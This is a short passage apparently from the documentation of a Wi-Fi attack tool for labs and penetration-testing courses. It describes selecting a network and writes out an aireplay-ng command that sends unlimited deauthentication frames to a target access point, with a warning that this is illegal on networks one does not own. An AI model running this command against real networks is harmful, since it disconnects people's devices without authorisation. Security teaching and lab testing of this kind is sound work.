Used ONLY for:

✔ controlled lab networks
✔ cybersecurity learning
✔ penetration testing courses
✔ demonstrating WPA/WPA2 weaknesses

### Process:

1. Select network from scan
2. Confirm
3. App sets channel
4. Runs:

```bash
aireplay-ng --deauth 0 -a <BSSID> <interface>
```

### Warning

Illegal on networks you don’t own.